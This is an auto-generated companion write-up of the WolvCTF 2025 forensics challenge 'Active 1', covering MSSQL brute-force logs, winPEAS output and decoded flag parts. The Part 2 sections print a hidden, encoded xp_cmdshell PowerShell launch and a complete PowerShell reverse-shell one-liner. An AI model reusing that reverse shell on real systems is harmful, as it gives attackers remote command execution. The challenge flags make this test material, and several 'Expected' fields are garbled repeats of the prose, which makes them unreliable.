# Active 1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-56EA175951916F57`
> Repository: WolvSec/WolvCTF-2025-Challenges-Public
> Original path: forens/Active 1/Solve/Solve.md
> Source: https://github.com/WolvSec/WolvCTF-2025-Challenges-Public/blob/3dcf56bfae15d1f8abc73174dbcade8e4ad0361b/forens/Active%201/Solve/Solve.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** WolvCTF 2025 Challenges Public
**Difficulty:** 

## Description

If we look at the invalid logons, we can see the attacker trying to brute force credentials. This spells out the first part of the flag,

## Concept

If we look at the invalid logons, we can see the attacker trying to brute force credentials. This spells out the first part of the flag,

## Objective

Reproduce the documented solution for Active 1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Part 1 - Infiltration
- Part 1 - Infiltration (command 2)
- Part 2 - Shell Access
- Part 2 - Shell Access (command 2)

## Tools

cyberchef

## Phases

### analysis: Part 1 - Infiltration

If we look at the invalid logons, we can see the attacker trying to brute force credentials. This spells out the first part of the flag,

```bash
┌──(kali㉿kali)-[~/ctf/Active/challenge/Users - Copy]
└─$ cat mssql_service/MSSQL13.SQLEXPRESS/MSSQL/Log/ERRORLOG
��2025-03-18 12:28:55.12 Server      Microsoft SQL Server 2016 (SP2) (KB4052908) - 13.0.5026.0 (X64)
        Mar 18 2018 09:11:49
        Copyright (c) Microsoft Corporation
        Express Edition (64-bit) on Windows Server 2019 Standard Evaluation 10.0  (Build 17763: ) (Hypervisor)

2025-03-18 12:28:55.13 Server      UTC adjustment: -7:00

...

2025-03-18 12:29:14.04 Server      Software Usage Metrics is disabled.
2025-03-18 13:28:27.74 spid52      Using 'dbghelp.dll' version '4.0.5'
2025-03-18 19:51:14.50 Logon       Error: 18456, Severity: 14, State: 5.
2025-03-18 19:51:14.50 Logon       Login failed for user 'root'. Reason: Could not find a login matching the name provided. [CLIENT: {target_ip}]
2025-03-18 19:51:15.13 Logon       Error: 18456, Severity: 14, State: 5.
2025-03-18 19:51:15.13 Logon       Login failed for user 'test'. Reason: Could not find a login matching the name provided. [CLIENT: {target_ip}]
2025-03-18 19:51:15.74 Logon       Error: 18456, Severity: 14, State: 5.
2025-03-18 19:51:15.74 Logon       Login failed for user 'admin'. Reason: Could not find a login matching the name provided. [CLIENT: {target_ip}]
2025-03-18 19:51:16.32 Logon       Error: 18456, Severity: 14, State: 5.
2025-03-18 19:51:16.32 Logon       Login failed for user 'bruteforcing'. Reason: Could not find a login matching the name provided. [CLIENT: {target_ip}]
2025-03-18 19:51:17.00 Logon       Error: 18456, Severity: 14, State: 5.
2025-03-18 19:51:17.00 Logon       Login failed for user 'this'. Reason: Could not find a login matching the name provided. [CLIENT: {target_ip}]
2025-03-18 19:51:17.85 Logon       Error: 18456, Severity: 14, State: 5.
2025-03-18 19:51:17.85 Logon       Login failed for user 'is'. Reason: Could not find a login matching the name provided. [CLIENT: {target_ip}]
2025-03-18 19:51:18.43 Logon       Error: 18456, Severity: 14, State: 5.
2025-03-18 19:51:18.43 Logon       Login failed for user 'the'. Reason: Could not find a login matching the name provided. [CLIENT: {target_ip}]
2025-03-18 19:51:19.05 Logon       Error: 18456, Severity: 14, State: 5.
2025-03-18 19:51:19.05 Logon       Login failed for user 'first'. Reason: Could not find a login matching the name provided. [CLIENT: {target_ip}]
2025-03-18 19:51:19.69 Logon       Error: 18456, Severity: 14, State: 5.
2025-03-18 19:51:19.69 Logon       Login failed for user 'part'. Reason: Could not find a login matching the name provided. [CLIENT: {target_ip}]
2025-03-18 19:51:20.31 Logon       Error: 18456, Severity: 14, State: 5.
2025-03-18 19:51:20.31 Logon       Login failed for user 'w'. Reason: Could not find a login matching the name provided. [CLIENT: {target_ip}]
2025-03-18 19:51:20.86 Logon       Error: 18456, Severity: 14, State: 5.
2025-03-18 19:51:20.86 Logon       Login failed for user 'c'. Reason: Could not find a login matching th
```

### analysis: Part 1 - Infiltration (command 2)

If we look at the invalid logons, we can see the attacker trying to brute force credentials. This spells out the first part of the flag,

Documented artifact:
<REDACTED_FLAG>

### exploitation: Part 2 - Shell Access

Lets check the processes information in winpeas to see if any XP_CMDSHELl commands were run by the MSSQL user: to decode https://cyberchef.org/#recipe=From_Base64('A-Za-z0-9%2B/%3D',true,false)Decode_text('UTF-16LE%20(1200)') We can see the flagpart2 variable in there Flag part 2:

Documented artifact:
┌──(kali㉿kali)-[~/ctf/Active/challenge/Users - Copy]
└─$ cat Public/Documents/winPEASOutput.txt                 
��ANSI color bit for Windows is not set. If you are executing this from a Windows terminal inside the host you should run 'REG ADD HKCU\Console /v VirtualTerminalLevel /t REG_DWORD /d 1' and then start a new CMD
Long paths are disabled, so the maximum length of a path supported is 260 chars (this may cause false negatives when looking for files). If you are admin, you can enable it with 'REG ADD HKLM\SYSTEM\CurrentControlSet\Control\FileSystem /v VirtualTerminalLevel /t REG_DWORD /d 1' and then start a new CMD

...

**Expected:** _xP_cmdsh311_w1th_d3fault_cr3ds_0r_

### exploitation: Part 2 - Shell Access (command 2)

Lets check the processes information in winpeas to see if any XP_CMDSHELl commands were run by the MSSQL user: to decode https://cyberchef.org/#recipe=From_Base64('A-Za-z0-9%2B/%3D',true,false)Decode_text('UTF-16LE%20(1200)') We can see the flagpart2 variable in there Flag part 2:

Documented artifact:
P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%c% Processes Information `%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%P%                                                                                                   

T%P%P%P%P%P%P%P%P%P%P%c% Interesting Processes -non Microsoft-
Z% Check if any interesting processes for memory dump or if you could overwrite some binary running https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/index.html#running-processes                                                         
    conhost(7856)[C:\Windows\system32\conhost.exe] -- POwn: MSSQL$SQLEXPRESS
    Command Line: \??\C:\Windows\system32\conhost.exe 0x4
   =================================================================================================

    cmd(1620)[C:\Windows\system32\cmd.exe] -- POwn: MSSQL$SQLEXPRESS
    Command Line: "C:\Windows\system32\cmd.exe" /c powershell -nop -w hidden -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQA5ADIALgAxADYAOAAuADEAOAA3AC4AMQAyADgAIgAsADEANAAzADMAKQA7ACQAcwB0

**Expected:** _xP_cmdsh311_w1th_d3fault_cr3ds_0r_

### exploitation: Part 2 - Shell Access (command 3)

Lets check the processes information in winpeas to see if any XP_CMDSHELl commands were run by the MSSQL user: to decode https://cyberchef.org/#recipe=From_Base64('A-Za-z0-9%2B/%3D',true,false)Decode_text('UTF-16LE%20(1200)') We can see the flagpart2 variable in there Flag part 2:

```bash
$client = New-Object System.Net.Sockets.TCPClient("{target_ip}",1433);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + "PS " + (pwd).Path + "> ";$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$encoded_flagpt2 = "X3hQX2NtZHNoMzExX3cxdGhfZDNmYXVsdF9jcjNkc18wcl8=s";$flagpt2 = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($encoded_flagpt2));Write-Output $flagpt2;$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()
```

**Expected:** _xP_cmdsh311_w1th_d3fault_cr3ds_0r_

### analysis: Part 3 - Getting a domain user

Read winpeas output again Here we can see a domain user's credentials in the Autologon! And some loot in the AltDefaultUserName, Lets decode using cyberchef: https://cyberchef.org/#recipe=From_Hex('Auto')&input=NjU2ZTYxNjI2YzMzNWYzNDc1NzQzMDZjNmY2NzMwNmU1ZjMwNmIzZjNmMjEzZjdk Flag part 3:

Documented artifact:
┌──(kali㉿kali)-[~/ctf/Active/challenge/Users - Copy]
└─$ cat Public/Documents/winPEASOutput.txt                 
��ANSI color bit for Windows is not set. If you are executing this from a Windows terminal inside the host you should run 'REG ADD HKCU\Console /v VirtualTerminalLevel /t REG_DWORD /d 1' and then start a new CMD
Long paths are disabled, so the maximum length of a path supported is 260 chars (this may cause false negatives when looking for files). If you are admin, you can enable it with 'REG ADD HKLM\SYSTEM\CurrentControlSet\Control\FileSystem /v VirtualTerminalLevel /t REG_DWORD /d 1' and then start a new CMD

...

**Expected:** output again Here we can see a domain user's credentials in the Autologon! And some loot in the AltDefaultUserName, Lets decode using cyberchef: https://cyberchef.

### analysis: Part 3 - Getting a domain user (command 2)

Read winpeas output again Here we can see a domain user's credentials in the Autologon! And some loot in the AltDefaultUserName, Lets decode using cyberchef: https://cyberchef.org/#recipe=From_Hex('Auto')&input=NjU2ZTYxNjI2YzMzNWYzNDc1NzQzMDZjNmY2NzMwNmU1ZjMwNmIzZjNmMjEzZjdk Flag part 3:

Documented artifact:
T%P%P%P%P%P%P%P%P%P%P%c% Looking for AutoLogon credentials
    Some AutoLogon credentials were found
    DefaultDomainName             :  WOLVCTF
    DefaultUserName               :  WOLVCTF\Dan
    DefaultPassword               :  DansSuperCoolPassw0rd!!
    AltDefaultUserName            :  loot-in-hex:656e61626c335f347574306c6f67306e5f306b3f3f213f7d

**Expected:** output again Here we can see a domain user's credentials in the Autologon! And some loot in the AltDefaultUserName, Lets decode using cyberchef: https://cyberchef.

### analysis: Part 3 - Getting a domain user (command 3)

Read winpeas output again Here we can see a domain user's credentials in the Autologon! And some loot in the AltDefaultUserName, Lets decode using cyberchef: https://cyberchef.org/#recipe=From_Hex('Auto')&input=NjU2ZTYxNjI2YzMzNWYzNDc1NzQzMDZjNmY2NzMwNmU1ZjMwNmIzZjNmMjEzZjdk Flag part 3:

Documented artifact:
enabl3_4ut0log0n_0k??!?}

**Expected:** output again Here we can see a domain user's credentials in the Autologon! And some loot in the AltDefaultUserName, Lets decode using cyberchef: https://cyberchef.

## Source

- Repository: `WolvSec/WolvCTF-2025-Challenges-Public`
- Path: `forens/Active 1/Solve/Solve.md`
- Commit: `3dcf56bfae15d1f8abc73174dbcade8e4ad0361b`
- URL: https://github.com/WolvSec/WolvCTF-2025-Challenges-Public/blob/3dcf56bfae15d1f8abc73174dbcade8e4ad0361b/forens/Active%201/Solve/Solve.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
